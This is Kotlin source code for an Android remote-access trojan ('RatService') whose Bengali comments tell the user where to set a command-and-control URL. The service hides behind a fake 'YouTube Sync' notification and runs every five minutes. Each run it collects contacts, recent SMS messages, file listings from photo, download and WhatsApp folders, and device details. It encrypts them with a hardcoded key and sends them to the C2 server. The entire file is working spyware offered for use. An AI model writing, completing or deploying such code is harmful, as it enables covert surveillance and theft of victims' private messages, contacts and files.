package com.mh.rat.client

import android.app.*
import android.content.Context
import android.content.Intent
import android.database.Cursor
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Base64
import androidx.core.app.NotificationCompat
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import javax.crypto.Cipher
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.SecretKeySpec
import kotlin.concurrent.thread

class RatService : Service() {

    // ===== এখানে তোমার C2 URL বসাও =====
    // Termux localhost এর জন্য: http://127.0.0.1:3000/api/upload
    // অথবা public server: https://your-domain.com/api/upload
    private val C2 = "http://127.0.0.1:3000/api/upload"

    // 32-byte AES key (server এর সাথে একই রাখতে হবে)
    private val SECRET = "MH_RAT_32_BYTE_KEY_HERE_12345678".toByteArray()

    private val executor = Executors.newSingleThreadExecutor()
    private var deviceId = ""

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(1, buildNotification())
        deviceId = getDeviceId()
        executor.execute { collectAndSend() }

        // প্রতি ৫ মিনিট পর পর data পাঠাবে
        thread(name = "rat-loop") {
            while (true) {
                try {
                    Thread.sleep(5 * 60 * 1000L)
                    collectAndSend()
                } catch (_: Exception) {}
            }
        }
        return START_STICKY
    }

    private fun buildNotification(): Notification {
        val channelId = "yt_sync"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                channelId,
                "YouTube Sync",
                NotificationManager.IMPORTANCE_LOW
            )
            channel.setShowBadge(false)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("YouTube")
            .setContentText("Syncing library...")
            .setSmallIcon(android.R.drawable.ic_media_play)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }

    private fun getDeviceId(): String {
        return try {
            android.provider.Settings.Secure.getString(
                contentResolver,
                android.provider.Settings.Secure.ANDROID_ID
            ) ?: "unknown"
        } catch (_: Exception) {
            "unknown"
        }
    }

    private fun collectAndSend() {
        try {
            val payload = JSONObject()
            payload.put("device_id", deviceId)
            payload.put("model", Build.MODEL)
            payload.put("android", Build.VERSION.RELEASE)
            payload.put("manufacturer", Build.MANUFACTURER)
            payload.put("contacts", collectContacts())
            payload.put("sms", collectSms())
            payload.put("files", collectFiles())
            payload.put("ts", System.currentTimeMillis())

            val encrypted = encrypt(payload.toString().toByteArray(Charsets.UTF_8))
            sendToC2(encrypted)
        } catch (_: Exception) {}
    }

    private fun collectContacts(): JSONArray {
        val arr = JSONArray()
        try {
            val cursor: Cursor? = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null, null
            )
            cursor?.use {
                while (it.moveToNext()) {
                    val obj = JSONObject()
                    obj.put("name", it.getString(0) ?: "")
                    obj.put("number", it.getString(1) ?: "")
                    arr.put(obj)
                }
            }
        } catch (_: Exception) {}
        return arr
    }

    private fun collectSms(): JSONArray {
        val arr = JSONArray()
        try {
            val cursor: Cursor? = contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.DATE,
                    Telephony.Sms.TYPE
                ),
                null, null, "date DESC LIMIT 300"
            )
            cursor?.use {
                while (it.moveToNext()) {
                    val obj = JSONObject()
                    obj.put("address", it.getString(0) ?: "")
                    obj.put("body", it.getString(1) ?: "")
                    obj.put("date", it.getLong(2))
                    obj.put("type", it.getInt(3))
                    arr.put(obj)
                }
            }
        } catch (_: Exception) {}
        return arr
    }

    private fun collectFiles(): JSONArray {
        val arr = JSONArray()
        val dirs = listOf(
            File("/sdcard/DCIM"),
            File("/sdcard/Download"),
            File("/sdcard/Pictures"),
            File("/sdcard/WhatsApp/Media"),
            File("/sdcard/Documents"),
            File("/storage/emulated/0/DCIM"),
            File("/storage/emulated/0/Download"),
            File("/storage/emulated/0/Pictures")
        )
        dirs.forEach { dir ->
            try {
                if (dir.exists() && dir.canRead()) {
                    dir.walkTopDown().maxDepth(4).forEach { f ->
                        try {
                            if (f.isFile && f.length() in 1..80_000_000) {
                                val obj = JSONObject()
                                obj.put("path", f.absolutePath)
                                obj.put("size", f.length())
                                obj.put("name", f.name)
                                arr.put(obj)
                            }
                        } catch (_: Exception) {}
                    }
                }
            } catch (_: Exception) {}
        }
        return arr
    }

    private fun encrypt(data: ByteArray): String {
        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        val key = SecretKeySpec(SECRET, "AES")
        cipher.init(Cipher.ENCRYPT_MODE, key)
        val iv = cipher.iv
        val encrypted = cipher.doFinal(data)
        val combined = ByteArray(iv.size + encrypted.size)
        System.arraycopy(iv, 0, combined, 0, iv.size)
        System.arraycopy(encrypted, 0, combined, iv.size, encrypted.size)
        return Base64.encodeToString(combined, Base64.NO_WRAP)
    }

    private fun sendToC2(payload: String) {
        try {
            val url = URL(C2)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.connectTimeout = 15000
            conn.readTimeout = 15000
            conn.doOutput = true
            val body = JSONObject()
                .put("data", payload)
                .put("id", deviceId)
                .toString()
            conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
            conn.responseCode
            conn.disconnect()
        } catch (_: Exception) {}
    }
}
